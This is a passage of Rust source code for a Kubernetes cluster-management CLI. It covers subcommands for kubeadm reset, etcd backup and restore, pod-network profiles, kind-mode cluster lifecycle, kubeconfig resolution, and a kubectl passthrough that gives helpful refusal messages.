    /// Runs the teardown Kubernetes documents — `kubeadm reset -f`, plus the
    /// iptables/IPVS flush, `/etc/cni/net.d` and `~/.kube` that reset
    /// explicitly leaves behind — on every host of the manifest: workers
    /// first, control-plane leader last, so a stacked etcd quorum is not taken
    /// down under the members still to be reset.
    ///
    /// DESTROYS every workload and all etcd data on those hosts. It exists
    /// because an interrupted bootstrap leaves a host that the next `kubeadm
    /// init` refuses, and until now `mode: ssh` had no way out of that state
    /// (`cluster destroy` removes VMs, which these hosts are not).
    Reset {
        /// Manifest with the `kind: KubernetesCluster` document (default: `./delonix-manifest.yaml`).
        #[arg(short = 'f', long, value_hint = clap::ValueHint::FilePath)]
        file: Option<PathBuf>,
        /// Reset only this host instead of the whole cluster.
        node: Option<String>,
        /// Skip the confirmation prompt (REQUIRED when stdin is not a terminal).
        #[arg(long)]
        force: bool,
    },
    /// Back up etcd's keyspace to a local file (VM-provisioned clusters only).
    ///
    /// `etcd.mode: stacked` (the kubeadm default) only — `etcd.mode:
    /// external` is not supported yet, and is refused by name rather than
    /// attempted. Reads the control-plane's own `apiserver-etcd-client`
    /// certificate over SSH; nothing on the cluster is changed.
    Backup {
        /// Cluster name.
        #[arg(add = ArgValueCandidates::new(super::complete::clusters))]
        name: String,
        /// Destination file. Omit = `<root>/clusters/<name>/etcd-snapshot-<unix-time>.db`.
        #[arg(long, value_hint = clap::ValueHint::FilePath)]
        to: Option<PathBuf>,
    },
    /// Restore etcd's keyspace from a snapshot taken with `cluster backup`.
    ///
    /// **DESTRUCTIVE.** Stops the control-plane's etcd, moves its data
    /// directory aside (never deletes it), restores into a fresh one under
    /// the existing member's own identity, and brings etcd back up.
    /// Single stacked control-plane only — refuses above one.
    Restore {
        /// Cluster name.
        #[arg(add = ArgValueCandidates::new(super::complete::clusters))]
        name: String,
        /// Snapshot file written by `cluster backup`.
        #[arg(long, value_hint = clap::ValueHint::FilePath)]
        from: PathBuf,
    },
}

/// `delonix cluster network …` — the OPERATION side of a pod-network profile.
///
/// Three questions an operator has after a cluster exists, none of which had
/// an answer before: what can I install, what is this cluster actually
/// running, and can I install it without network reach.
#[derive(Subcommand)]
pub enum NetworkCmd {
    /// List the pod-network profiles, their pinned versions and their support
    /// level.
    ///
    /// Prints what this binary would install, not what a web page says: the
    /// version, the artefact digest, the dataplanes rendered, the kube-proxy
    /// modes, whether the profile enforces `NetworkPolicy`, and — for an
    /// experimental one — the reason it is experimental.
    Profiles,
    /// What pod network a cluster is ACTUALLY running, and whether it is what
    /// was asked for.
    ///
    /// Reads both sides: the record this engine wrote when it installed
    /// (desired) and the live cluster's own DaemonSets (observed). A
    /// divergence between them is reported as one, and exits non-zero — a
    /// status that returns 0 over a cluster running a different CNI than its
    /// manifest declares is the dishonest reporting this repo removes
    /// elsewhere.
    Status {
        /// Cluster name. Omit when there is only one cached.
        #[arg(add = ArgValueCandidates::new(super::complete::cached_kubeconfigs))]
        name: Option<String>,
    },
    /// Download and verify the install artefacts into the local cache, for an
    /// offline install later.
    ///
    /// Run it on a machine with reach, then copy `<root>/net-profiles/` to the
    /// machine that will bootstrap the cluster and pass `--cni-offline`. Every
    /// artefact is verified against the digest this release pins; a mismatch
    /// fails and caches nothing.
    Fetch {
        /// Which profile's artefacts. Omit for every profile this release
        /// ships, plus Multus.
        #[arg(long, value_parser = ["cilium", "calico", "flannel", "multus"])]
        cni: Option<String>,
    },
}

pub fn run(action: ClusterCmd) -> Result<()> {
    if let ClusterCmd::Init {
        dir,
        name,
        image,
        force,
    } = action
    {
        return cmd_init(super::scaffold::Target::Cluster, dir, name, image, force);
    }
    // Native kind mode — does not touch SSH/VMs nor need a manifest.
    match action {
        // Handled at the top of `run` (does a `return`).
        ClusterCmd::Init { .. } => unreachable!("tratado acima"),
        ClusterCmd::Create {
            ref name,
            api_port,
            workers,
            control_planes,
            ref image,
            ref pod_subnet,
            ref service_subnet,
            ref cni,
            ref config,
            retain,
        } => {
            let (images, store) = super::util::open_stores()?;
            // `--config <kind.yaml>` makes the kind config the source of truth
            // for everything it declares; a value it omits falls back to the
            // flag (or kind's default). The two cannot silently disagree:
            // `kind_cluster_from_config` refuses a flag that the config also
            // sets to a different value.
            let kcfg = if let Some(path) = config {
                let path = super::manifest::resolve_path(Some(path.clone()))?;
                let text = std::fs::read_to_string(&path).map_err(|e| {
                    Error::not_found_or_io(e, || {
                        super::po::tf(
                            "kind config {path}",
                            &[("path", &path.display().to_string())],
                        )
                    })
                })?;
                Some(super::kindconfig::parse(
                    &text,
                    &path.display().to_string(),
                )?)
            } else {
                None
            };
            let kind_cluster = build_create_kind_cluster(CreateKindArgs {
                name: name.clone(),
                api_port,
                workers,
                control_planes,
                image: image.clone(),
                pod_subnet: pod_subnet.clone(),
                service_subnet: service_subnet.clone(),
                cni: cni.clone(),
                config: kcfg,
            })?;
            let name = match kind_cluster.name {
                Some(n) => n,
                None => super::kindmode::random_cluster_name(&store)?,
            };
            return super::kindmode::create(
                &images,
                &store,
                &super::kindmode::KindCluster {
                    retain,
                    name,
                    image: kind_cluster.image,
                    api_port: kind_cluster.api_port,
                    pod_subnet: kind_cluster.pod_subnet,
                    service_subnet: kind_cluster.service_subnet,
                    control_planes: kind_cluster.control_planes,
                    cni: kind_cluster.cni,
                    k8s_version: None,
                    workers: kind_cluster.workers,
                },
            );
        }
        ClusterCmd::Prune { ref names, force } => {
            let (_, store) = super::util::open_stores()?;
            // With names, this is also the gate: a name that is not an orphan
            // is refused HERE, before the prompt, so the question is never
            // asked about a set that does not match what was typed.
            let doomed = super::kindmode::prune_selection(&store, names)?;
            let preview = (!doomed.is_empty()).then(|| {
                super::prune::listed(
                    &super::prune::by_count(
                        doomed.len(),
                        super::po::t("The leftover state of 1 cluster will be removed:"),
                        super::po::tf(
                            "The leftover state of {n} clusters will be removed:",
                            &[("n", &doomed.len().to_string())],
                        ),
                    ),
                    &doomed,
                )
            });
            if !super::prune::confirm(
                force,
                super::po::t(
                    "`cluster prune` removes the state of clusters with no nodes left — pass \
                     --force to confirm when not on a terminal",
                ),
                preview,
                super::po::t(
                    "Also removes their kubeconfig and the matching `~/.kube/config` context. \
                     Continue? [y/N]",
                ),
            )? {
                return Ok(());
            }
            let n = super::kindmode::prune(&doomed)?;
            let mut tally = super::output::Tally::done();
            tally.add(super::po::t("cluster leftovers"), n as u64);
            super::prune::print_freed(&tally, None);
            return Ok(());
        }
        ClusterCmd::Load {
            images: ref refs,
            ref name,
        } => {
            let (images, store) = super::util::open_stores()?;
            return super::kindmode::load(&images, &store, refs, name.as_deref());
        }
        ClusterCmd::Stop {
            ref name,
            ref positional,
        } => {
            if let Some(p) = positional {
                return Err(refuse_positional_name("stop", p));
            }
            let (_, store) = super::util::open_stores()?;
            return super::kindmode::stop(&store, name.as_deref());
        }
        ClusterCmd::Start {
            ref name,
            ref positional,
            timeout,
            no_wait,
        } => {
            if let Some(p) = positional {
                return Err(refuse_positional_name("start", p));
            }
            let (images, store) = super::util::open_stores()?;
            let wait = (!no_wait).then(|| std::time::Duration::from_secs(timeout));
            return super::kindmode::start(&images, &store, name.as_deref(), wait);
        }
        ClusterCmd::Destroy { ref name, force } => {
            // VM/SSH-provisioned clusters have no destroy of their own today
            // (KaaS capability audit, gap #10 — lived through directly while
            // tearing down this same audit's own test cluster by hand).
            // Checked only when a NAME is given: a VM-cluster match on an
            // omitted name would have to disambiguate against a kind-mode
            // cluster that might ALSO be "the only one", which is a second
            // decision this fix does not need to make to close the gap —
            // the omitted-name path keeps its exact previous behavior.
            if let Some(n) = name {
                let vms = cluster_vm_names(n)?;
                if !vms.is_empty() {
                    return destroy_vm_cluster(n, &vms, force);
                }
            }
            let (images, store) = super::util::open_stores()?;
            return super::kindmode::destroy(&images, &store, name.as_deref(), force);
        }
        _ => {}
    }
    match action {
        // Already handled above (native kind mode / init) — the top of `run` does a `return`.
        ClusterCmd::Create { .. }
        | ClusterCmd::Init { .. }
        | ClusterCmd::Load { .. }
        | ClusterCmd::Prune { .. }
        | ClusterCmd::Stop { .. }
        | ClusterCmd::Start { .. }
        | ClusterCmd::Destroy { .. } => {
            unreachable!("tratados acima")
        }
        ClusterCmd::Ls { all, output } => cmd_ls(all, output),
        ClusterCmd::Kube { action } => super::kube::run(action),
        ClusterCmd::Apply { file, cri_bin } => {
            let path = manifest::resolve_path(file)?;
            // A real kind config (`kind.x-k8s.io/v1alpha4`) is NOT a delonix
            // manifest — the manifest loader would reject its apiVersion group.
            // Detect it first and route it to the kind parser; the delonix
            // path is unchanged for everything else.
            let text = std::fs::read_to_string(&path).map_err(|e| {
                Error::not_found_or_io(e, || {
                    super::po::tf("reading {path}", &[("path", &path.display().to_string())])
                })
            })?;
            if super::kindconfig::looks_like_kind_config(&text) {
                return apply_kind_config(&text, &path.display().to_string());
            }
            let docs = manifest::load(&path)?;
            apply(&docs, cri_bin.as_deref())
        }
        ClusterCmd::Kubeadm {
            name,
            control_plane,
            workers,
            vm_image,
            network,
            ssh_key,
            vcpus,
            memory,
            k8s_version,
            pod_subnet,
            service_subnet,
            cni,
            cni_dataplane,
            kube_proxy,
            cni_mtu,
            node_mtu,
            cni_interface,
            multus,
            hubble,
            experimental_cni,
            cni_offline,
            boot_timeout,
            copy_kubeconfig,
            etcd_cluster,
            cri_bin,
            use_context,
        } => {
            let name = match name {
                Some(n) => n,
                None => random_kubeadm_cluster_name(&state_root())?,
            };
            // The flags and `spec.network` are the SAME block, built here
            // once — so a value the manifest accepts cannot be a value the
            // flag silently drops. Built BEFORE the refusal below, because
            // the refusal needs it.
            let net_block = NetworkBlock {
                dataplane: cni_dataplane,
                kube_proxy,
                mtu: cni_mtu,
                node_mtu,
                ip_family: None,
                interface: cni_interface,
                multus,
                hubble,
                experimental: experimental_cni,
                offline: cni_offline,
            };
            // BUG FIXED HERE, found by running it: the pod-network refusal
            // promises "Nothing was created", and creating the cluster's own
            // network before it made that promise FALSE — a refused
            // `cluster kubeadm` left a network behind, and leaked one more on
            // every retry.
            //
            // It asks the WHOLE network question and not just the CNI name,
            // because every part of it can refuse: the dataplane, the
            // kube-proxy mode, the MTU against the encapsulation, the CIDR
            // arithmetic, the support level. `net_profiles::validate` is pure
            // and `provision_and_apply` runs it again for its other callers,
            // so asking here costs nothing and keeps the promise the message
            // makes.
            super::net_profiles::validate(&network_request_parts(
                &cni,
                &net_block,
                &pod_subnet,
                &service_subnet,
                "vm",
                control_plane.saturating_add(workers),
            ))?;
            // Same promise, same reason: before the network exists.
            let node_backend = resolve_node_backend()?;
            // `--network` omitted: the cluster gets its own, the same way kind
            // mode has always given each cluster one (`cluster_net`). Resolved
            // BEFORE `name` moves into the args below.
            let network = match network {
                Some(n) => n,
                None => ensure_cluster_network(&name, &pod_subnet, &service_subnet)?,
            };
            provision_and_apply(ProvisionArgs {
                name,
                node_backend,
                control_plane,
                workers,
                vm_image,
                network,
                ssh_key,
                vcpus,
                memory,
                k8s_version,
                pod_subnet,
                service_subnet,
                cni,
                net_block,
                boot_timeout,
                copy_kubeconfig,
                etcd_cluster,
                cri_bin,
                use_context,
            })
        }
        ClusterCmd::Network(cmd) => cmd_network(cmd),
        ClusterCmd::Kubeconfig { name } => cmd_kubeconfig(name),
        ClusterCmd::Health { name } => cmd_health(name.as_deref()),
        ClusterCmd::Drain {
            name,
            node,
            ignore_daemonsets,
            delete_emptydir_data,
            force,
            timeout,
        } => {
            let name = resolve_kubeconfig_name(name)?;
            drain_node(
                &name,
                &node,
                ignore_daemonsets,
                delete_emptydir_data,
                force,
                timeout.as_deref(),
            )
        }
        ClusterCmd::Uncordon { name, node } => {
            let name = resolve_kubeconfig_name(name)?;
            uncordon_node(&name, &node)
        }
        ClusterCmd::Upgrade {
            file,
            to,
            node,
            no_drain,
        } => cmd_upgrade(file, &to, node.as_deref(), no_drain),
        ClusterCmd::Reset { file, node, force } => cmd_reset(file, node.as_deref(), force),
        ClusterCmd::Backup { name, to } => super::etcd_backup::backup(&name, to),
        ClusterCmd::Restore { name, from } => super::etcd_backup::restore(&name, &from),
    }
}

/// Cluster names with a cached kubeconfig under the state root, sorted.
/// Covers BOTH cluster types — kind-mode (`kindmode::kubeconfig_path`) and
/// kubeadm/SSH (`fetch_kubeconfig`'s `dest`) write to the identical
/// `<root>/clusters/<name>-kubeconfig.yaml`, unlike `complete::clusters()`,
/// which only sees kind-mode's container labels. Best-effort: a missing or
/// unreadable directory is "none cached", not an error.
///
/// ONLY the state root, never `$HOME`: this is what `cluster kubeconfig`
/// resolves an omitted name against and then reads, so a name from
/// `~/.kube/config-<name>` would be picked (or counted) and then not found.
/// Mixing them made an empty `DELONIX_ROOT` report "2 cluster kubeconfigs
/// cached" on a host with real clusters.
fn cached_kubeconfig_names() -> Vec<String> {
    cached_kubeconfig_names_in(&state_root())
}

fn cached_kubeconfig_names_in(root: &Path) -> Vec<String> {
    let dir = root.join("clusters");
    let mut names: Vec<String> = std::fs::read_dir(&dir)
        .into_iter()
        .flatten()
        .flatten()
        .filter_map(|e| {
            e.file_name()
                .to_str()
                .and_then(|f| f.strip_suffix("-kubeconfig.yaml"))
                .map(String::from)
        })
        .collect();
    names.sort();
    names
}

/// Every name `kubeconfig_path_or_hint` can find credentials for: the cache
/// plus the kubeconfigs `delonix-deploy` writes, named after `cluster.name` —
/// the same second place that function reads. Listing only the cache made its
/// hint LIE: it said `delonix-dev` was unavailable on a machine where
/// `delonix cluster --name <name> get nodes` worked for that very name, because that
/// cluster is provisioned by Ansible and never enters the engine's cache.
/// Used for that hint only — never to resolve an omitted name.
fn reachable_kubeconfig_names_in(root: &Path, home: Option<&Path>) -> Vec<String> {
    let mut names = cached_kubeconfig_names_in(root);
    if let Some(home) = home {
        names.extend(
            std::fs::read_dir(home.join(".kube"))
                .into_iter()
                .flatten()
                .flatten()
                .filter_map(|e| {
                    e.file_name()
                        .to_str()
                        .and_then(|f| f.strip_prefix("config-"))
                        .map(String::from)
                }),
        );
    }
    names.sort();
    names.dedup();
    names
}

/// An explicit name passes through as-is (existence is checked when the file
/// is actually read); omitted, this is the same "0/1/many, list the names,
/// never guess" rule `resolve_vm_image` already uses for VM images.
fn resolve_kubeconfig_name(explicit: Option<String>) -> Result<String> {
    resolve_kubeconfig_name_in(explicit, &state_root())
}

fn resolve_kubeconfig_name_in(explicit: Option<String>, root: &Path) -> Result<String> {
    if let Some(n) = explicit {
        return Ok(n);
    }
    let mut names = cached_kubeconfig_names_in(root);
    match names.len() {
        0 => Err(Error::Invalid(
            super::po::t(
                "no cluster kubeconfig cached — run `cluster create`/`cluster apply`/`cluster kubeadm` first",
            )
            .into(),
        )),
        1 => Ok(names.remove(0)),
        n => Err(Error::Invalid(super::po::tf(
            "{n} cluster kubeconfigs cached — say which one. Available: {names}",
            &[("n", &n.to_string()), ("names", &names.join(", "))],
        ))),
    }
}

fn cmd_kubeconfig(name: Option<String>) -> Result<()> {
    let name = resolve_kubeconfig_name(name)?;
    let path = state_root()
        .join("clusters")
        .join(format!("{name}-kubeconfig.yaml"));
    let content = std::fs::read(&path).map_err(|_| {
        let names = cached_kubeconfig_names();
        let hint = if names.is_empty() {
            super::po::t("run `cluster create`/`cluster apply`/`cluster kubeadm` first").into()
        } else {
            super::po::tf("available: {names}", &[("names", &names.join(", "))])
        };
        Error::NotFound(format!("cluster kubeconfig: {name} ({hint})"))
    })?;
    use std::io::Write;
    std::io::stdout().write_all(&content)?;
    Ok(())
}

/// `cluster ls`'s body — also the target of the generic `get clusters`.
///
/// The two verbs pass different `all`, on purpose: `get` is the kubectl-shaped
/// verb and `kubectl get` lists a resource whatever state it is in, while `ls`
/// is the docker-shaped one and `docker ps` lists what is up.
pub(crate) fn cmd_ls(all: bool, output: super::output::OutputFormat) -> Result<()> {
    let output = super::config::resolve_output(&super::util::state_root(), output);
    let (_, store) = super::util::open_stores()?;
    super::kindmode::list(&store, all, output)
}

/// `cluster delete`'s old body — now also the target of the generic `delete clusters`.
pub(crate) fn cmd_delete(name: &str) -> Result<()> {
    let (images, store) = super::util::open_stores()?;
    super::kindmode::delete(&images, &store, name)
}

/// The target of the generic `describe kubernetesclusters` — no native
/// `cluster describe` subcommand exists, and this Kind does not need one yet.
pub(crate) fn cmd_describe(name: &str) -> Result<()> {
    let (_, store) = super::util::open_stores()?;
    super::kindmode::describe(&store, name)
}

fn cmd_health(name: Option<&str>) -> Result<()> {
    let (_, store) = super::util::open_stores()?;
    super::kindmode::health(&store, name)
}

/// The cached kubeconfig path for `name`, or a clear error naming what
/// IS cached — same "0/1/many, list the names, never guess" shape
/// `resolve_kubeconfig_name` already uses, but this one runs after the name
/// is already resolved (or given explicitly by `cluster upgrade`, which
/// reads it straight off the manifest and never goes through
/// `resolve_kubeconfig_name` at all).
/// Two places, in this order, and the second one is the point.
///
/// The engine's own cache holds the clusters the engine created. A cluster
/// provisioned by something else leaves nothing there -- and `~/.kube/config-<name>`
/// is exactly what `delonix-deploy`'s `k8s_control_plane` role writes for every
/// cluster it builds, naming the file after `cluster.name`.
///
/// Reading it is NOT the engine claiming to own those clusters: it does not
/// list them, does not track them, and cannot create or destroy them. It is
/// being handed a name and finding the credentials for it, which is what an
/// operator does by hand today with `export KUBECONFIG=`.
/// `delonix cluster --name <cluster> <kubectl args...>`: `kubectl` against a
/// cluster by NAME, everything after the name passed through untouched.
///
/// Deliberately a passthrough and not a reimplementation: `run_kubectl`'s own
/// doc comment states the rule -- shell out to the host's real client -- and a
/// table that is ALMOST `kubectl`'s, subtly different per Kind, is worse than
/// no table. What this removes is the real friction, which was never the
/// printing: it was finding and exporting the right KUBECONFIG for the cluster
/// you meant.
///
/// The name is an OPTION, not the first word, since 2026-12-07. The removed
/// positional form (the cluster name right after `cluster`, then the kubectl
/// words) read like a subcommand named after the cluster, and the words after
/// it were checked by nobody: a trailing `ls` reached kubectl as the plugin
/// `ls` and died on «flags cannot be placed before plugin name», because the
/// kubeconfig went in as a flag before it.
pub fn run_named(name: &str, args: &[String]) -> Result<()> {
    let Some(first) = args.first() else {
        return Err(Error::Invalid(super::po::tf(
            "cluster --name {name}: nothing to run — e.g. `delonix cluster --name {name} get pods`",
            &[("name", name)],
        )));
    };
    // A leading flag (`-n kube-system get pods`) is kubectl's to read: which
    // word after it is the verb depends on which flags take a value.
    // The name first: `--name get pods` is a verb in the name slot, and that
    // is the refusal to give, not «'pods' is not a kubectl command».
    let kubeconfig = kubeconfig_path_or_hint(name)?;
    if !first.starts_with('-') && !is_kubectl_command(first) && !kubectl_plugin_on_path(first) {
        return Err(not_a_kubectl_command(name, first));
    }
    run_kubectl(name, &kubeconfig, args)
}

/// The refusal for a word after `--name <cluster>` that kubectl does not have.
/// A `cluster` subcommand typed there is the likely slip (`--name gdg ls`), so
/// that one gets the command it meant.
fn not_a_kubectl_command(name: &str, word: &str) -> Error {
    // `--name gdg start`: the subcommand takes `--name` itself, so the command
    // meant is `cluster start --name gdg`, cluster and all.
    if cluster_subcommand_takes_name(word) {
        return Error::Invalid(super::po::tf(
            "'{word}' is a `delonix cluster` subcommand, not a kubectl one — the cluster goes \
             after it: `delonix cluster {word} --name {name}`",
            &[("word", word), ("name", name)],
        ));
    }
    if cluster_subcommand_names().iter().any(|s| s == word) {
        return Error::Invalid(super::po::tf(
            "'{word}' is a `delonix cluster` subcommand, not a kubectl one — run it as \
             `delonix cluster {word}` (`--name {name}` sends what follows to kubectl)",
            &[("word", word), ("name", name)],
        ));
    }
    Error::Invalid(super::po::tf(
        "'{word}' is not a kubectl command (nor a `kubectl-{word}` plugin on PATH) — \
         see `kubectl help`; e.g. `delonix cluster --name {name} get pods`",
        &[("word", word), ("name", name)],
    ))
}

/// `delonix cluster <words…>` with no `--name` and no subcommand: the
/// positional form that was removed, or a subcommand typed wrong.
pub fn refuse_positional(args: &[String]) -> Error {
    match args.split_first() {
        // A kubectl verb right after `cluster` (`get pods`, `describe x`):
        // kubectl words with no cluster named. Reading the verb as the cluster name
        // would suggest `--name describe x`, which is nonsense.
        Some((first, _)) if is_kubectl_command(first) => Error::Invalid(super::po::tf(
            "'{first}' is a kubectl command and no cluster was named — `delonix cluster \
             --name <cluster> {args}` (the clusters: `delonix cluster ls`)",
            &[("first", first), ("args", &args.join(" "))],
        )),
        Some((first, rest)) if !rest.is_empty() => Error::Invalid(super::po::tf(
            "`delonix cluster {first} …` is no longer accepted — the cluster is named with \
             `--name`: `delonix cluster --name {first} {rest}`",
            &[("first", first), ("rest", &rest.join(" "))],
        )),
        Some((first, _)) => Error::Invalid(super::po::tf(
            "'{first}' is not a `delonix cluster` subcommand (see `delonix cluster --help`); \
             to run kubectl against a cluster: `delonix cluster --name <cluster> get pods`",
            &[("first", first)],
        )),
        None => Error::Invalid(super::po::t("see `delonix cluster --help`").to_string()),
    }
}

/// `cluster start <name>` / `cluster stop <name>`: the spelling `--name`
/// replaced, refused with the one to type instead.
pub(crate) fn refuse_positional_name(verb: &str, name: &str) -> Error {
    Error::Invalid(super::po::tf(
        "`delonix cluster {verb} {name}` is no longer accepted — the cluster is named with \
         `--name`: `delonix cluster {verb} --name {name}`",
        &[("verb", verb), ("name", name)],
    ))
}

/// The names (and aliases) of `delonix cluster`'s own subcommands, read off
/// the clap tree so the refusal above cannot drift from it.
fn cluster_subcommand_names() -> Vec<String> {
    use clap::Subcommand;
    let cmd = ClusterCmd::augment_subcommands(clap::Command::new("cluster"));
    cmd.get_subcommands()
        .flat_map(|c| {
            std::iter::once(c.get_name().to_string()).chain(c.get_all_aliases().map(str::to_string))
        })
        .collect()
}

/// Does the `cluster` subcommand `word` (or alias) take a `--name` of its own?
fn cluster_subcommand_takes_name(word: &str) -> bool {
    use clap::Subcommand;
    let cmd = ClusterCmd::augment_subcommands(clap::Command::new("cluster"));
    let takes = cmd
        .get_subcommands()
        .find(|c| c.get_name() == word || c.get_all_aliases().any(|a| a == word))
        .is_some_and(|c| c.get_arguments().any(|a| a.get_long() == Some("name")));
    takes
}

/// Is `kubectl-<word>` (or `kubectl-<word with _ for ->`) an executable on
/// PATH? kubectl runs plugins by that name, and refusing them would take
/// `delonix cluster --name x ctx` away from whoever installed one.
fn kubectl_plugin_on_path(word: &str) -> bool {
    use std::os::unix::fs::PermissionsExt;
    if word.contains('/') {
        return false;
    }
    let Some(path) = std::env::var_os("PATH") else {
        return false;
    };
    let names = [
        format!("kubectl-{word}"),
        format!("kubectl-{}", word.replace('-', "_")),
    ];
    std::env::split_paths(&path).any(|dir| {
        names.iter().any(|n| {
            std::fs::metadata(dir.join(n))
                .map(|m| m.is_file() && m.permissions().mode() & 0o111 != 0)
                .unwrap_or(false)
        })
    })
}

fn kubeconfig_candidates(name: &str, root: &Path, home: Option<&Path>) -> Vec<PathBuf> {
    let mut v = vec![root
        .join("clusters")
        .join(format!("{name}-kubeconfig.yaml"))];
    if let Some(h) = home {
        v.push(h.join(".kube").join(format!("config-{name}")));
    }
    v
}

/// Is `word` one of kubectl's own commands — the list `kubectl help` prints
/// (kubectl 1.3x, 2026-12-07), plus `help`, `options` and `alpha`?
///
/// Two uses. After `--name <cluster>`, a first word that is NOT here (and is
/// no plugin) is refused before kubectl is run. And when a name has no
/// kubeconfig and IS here, the slip is a verb typed where the cluster name
/// belongs (`--name get pods`), which the refusal says instead of hunting for
/// a cluster called `get`.
fn is_kubectl_command(word: &str) -> bool {
    matches!(
        word,
        // Basic commands
        "create" | "expose" | "run" | "set" | "explain" | "get" | "edit" | "delete"
            // Deploy commands
            | "rollout" | "scale" | "autoscale"
            // Cluster management
            | "certificate" | "cluster-info" | "top" | "cordon" | "uncordon" | "drain" | "taint"
            // Troubleshooting and debugging
            | "describe" | "logs" | "attach" | "exec" | "port-forward" | "proxy" | "cp" | "auth"
            | "debug" | "events"
            // Advanced
            | "diff" | "apply" | "patch" | "replace" | "wait" | "kustomize"
            // Settings
            | "label" | "annotate" | "completion"
            // Other
            | "api-resources" | "api-versions" | "config" | "kuberc" | "plugin" | "version"
            | "help" | "options" | "alpha"
    )
}

fn kubeconfig_path_or_hint(name: &str) -> Result<PathBuf> {
    let home = std::env::var_os("HOME").map(PathBuf::from);
    let candidatos = kubeconfig_candidates(name, &state_root(), home.as_deref());
    if let Some(p) = candidatos.iter().find(|p| p.exists()) {
        return Ok(p.clone());
    }
    let cache = candidatos[0].clone();
    let names = reachable_kubeconfig_names_in(&state_root(), home.as_deref());
    let avail = if names.is_empty() {
        super::po::t("run `cluster create`/`cluster apply`/`cluster kubeadm` first").into()
    } else {
        super::po::tf("available: {names}", &[("names", &names.join(", "))])
    };
    // The frequent slip: a kubectl verb typed where the CLUSTER NAME belongs,
    // so the verb lands in the name slot. Say THAT instead of "no kubeconfig
    // for cluster 'get'", which sends the reader hunting for a cluster they
    // never made.
    if is_kubectl_command(name) {
        let first = names.first().cloned();
        let example = first.as_deref().unwrap_or("<cluster>");
        return Err(Error::Invalid(super::po::tf(
            "'{name}' is a kubectl command, not a cluster name — `--name` takes the cluster: \
             `delonix cluster --name {ex} {name} ...` ({avail})",
            &[("name", name), ("ex", example), ("avail", &avail)],
        )));
    }
    // Naming BOTH paths that were tried, because "no kubeconfig" sends the
    // reader looking in the wrong one half the time.
    Err(Error::NotFound(super::po::tf(
        "kubeconfig for cluster '{name}' — tried {cache} and ~/.kube/config-{name} ({hint})",
        &[
            ("name", name),
            ("cache", &cache.display().to_string()),
            ("hint", &avail),
        ],
    )))
}

fn no_kubectl() -> Error {
    Error::Unavailable(
        super::po::t(
            "kubectl not found on PATH, and this cluster has no running kind-mode control-plane \
             to run it in — install it: https://kubernetes.io/docs/tasks/tools/",
        )
        .into(),
    )
}

/// `kubectl` on the OPERATOR's own machine — never reimplemented here, same
/// "shell out to the host's real client" rule `remote::ssh_run` already
/// follows for `ssh`. `ENOENT` renders as "No such file or directory", which
/// sends the reader looking for a missing FILE rather than a missing TOOL —
/// the exact trap `vmimage::tool_failure_hint`'s own doc comment names for
/// `virt-customize`; named directly here instead, since `kubectl` has no
/// image-build package table to look up.
///
/// The kubeconfig goes in through `KUBECONFIG`, not `--kubeconfig=`: kubectl
/// refuses any flag placed before a PLUGIN name («flags cannot be placed
/// before plugin name»), so the flag broke every plugin.
///
/// Without a `kubectl` here, a kind-mode cluster answers through the one in its
/// control-plane (#1771).
fn run_kubectl(name: &str, kubeconfig: &Path, args: &[String]) -> Result<()> {
    let status = Command::new("kubectl")
        .env("KUBECONFIG", kubeconfig)
        .args(args)
        .status();
    let failed = |code: String| {
        Error::Invalid(super::po::tf(
            "kubectl {args}: failed (exit {code})",
            &[("args", &args.join(" ")), ("code", &code)],
        ))
    };
    if matches!(&status, Err(e) if e.kind() == std::io::ErrorKind::NotFound) {
        match super::kindmode::kubectl_in_node(name, args) {
            // 141: the reader of a pipe went away, as below.
            Some(code) => {
                return match code? {
                    0 | 141 => Ok(()),
                    n => Err(failed(n.to_string())),
                }
            }
            None => return Err(no_kubectl()),
        }
    }
    match status {
        Ok(s) if s.success() => Ok(()),
        // `… get pods | head`: the reader went away and kubectl died of
        // SIGPIPE, which is how a pipeline ends, not a failure to report.
        Ok(s) if std::os::unix::process::ExitStatusExt::signal(&s) == Some(libc::SIGPIPE) => Ok(()),
        Ok(s) => Err(failed(
            s.code()
                .map(|c| c.to_string())
                .unwrap_or_else(|| "?".into()),
        )),
        Err(e) => Err(Error::Invalid(super::po::tf(
            "running kubectl: {e}",
            &[("e", &e.to_string())],
        ))),
    }
}

/// Shared by the `cluster drain` CLI verb and `cluster upgrade`'s own
/// automatic drain-before-touching-a-node step — one implementation, so the
/// two never drift on which flags a drain actually passes.
pub(crate) fn drain_node(
    name: &str,
    node: &str,
    ignore_daemonsets: bool,
    delete_emptydir_data: bool,
    force: bool,
    timeout: Option<&str>,
) -> Result<()> {
    let kubeconfig = kubeconfig_path_or_hint(name)?;
    let mut args: Vec<String> = vec!["drain".into(), node.into()];
    if ignore_daemonsets {
        args.push("--ignore-daemonsets".into());
    }
    if delete_emptydir_data {
        args.push("--delete-emptydir-data".into());
    }
    if force {
        args.push("--force".into());
    }
    if let Some(t) = timeout {
        args.push(format!("--timeout={t}"));
    }
    run_kubectl(name, &kubeconfig, &args)?;
    println!(
        "{}",
        super::po::tf(
            "cluster '{name}': node {node} drained",
            &[("name", name), ("node", node)],
        )
    );
    Ok(())
}

/// See [`drain_node`] — same sharing rationale, the other half of the pair.
pub(crate) fn uncordon_node(name: &str, node: &str) -> Result<()> {
    let kubeconfig = kubeconfig_path_or_hint(name)?;
    run_kubectl(
        name,
        &kubeconfig,
        &["uncordon".to_string(), node.to_string()],
    )?;
    println!(
        "{}",
        super::po::tf(
            "cluster '{name}': node {node} uncordoned",
            &[("name", name), ("node", node)],
        )
    );
    Ok(())
}

/// The one `kind: KubernetesCluster` document a manifest must declare for
/// `cluster upgrade` to act on — deliberately refuses more than one, unlike
/// `apply()` (which applies every Cluster doc it finds): an upgrade touches
/// live, already-bootstrapped hosts one at a time, and guessing which of
/// several clusters in one manifest the operator meant would be exactly the
/// silent-wrong-target class of bug `valid_endpoint`'s own history already
/// warns about.
fn single_cluster_doc(docs: &[ManifestDoc]) -> Result<(&ManifestDoc, ClusterSpec)> {
    let clusters = manifest::of_kind(docs, k::CLUSTER);
    match clusters.as_slice() {
        [doc] => {
            let spec: ClusterSpec = manifest::spec_of(doc)?;
            Ok((doc, spec))
        }
        [] => Err(Error::Invalid(
            super::po::t("no `kind: KubernetesCluster` document in the manifest").into(),
        )),
        _ => Err(Error::Invalid(
            super::po::t(
                "more than one `kind: KubernetesCluster` document — `cluster upgrade` upgrades \
                 one cluster at a time, say which with a manifest that declares only it",
            )
            .into(),
        )),
    }
}

/// Finds a control-plane-join or worker host by its label (hostname, or IP
/// when no hostname is set — same identity `HostSpec::label()` already
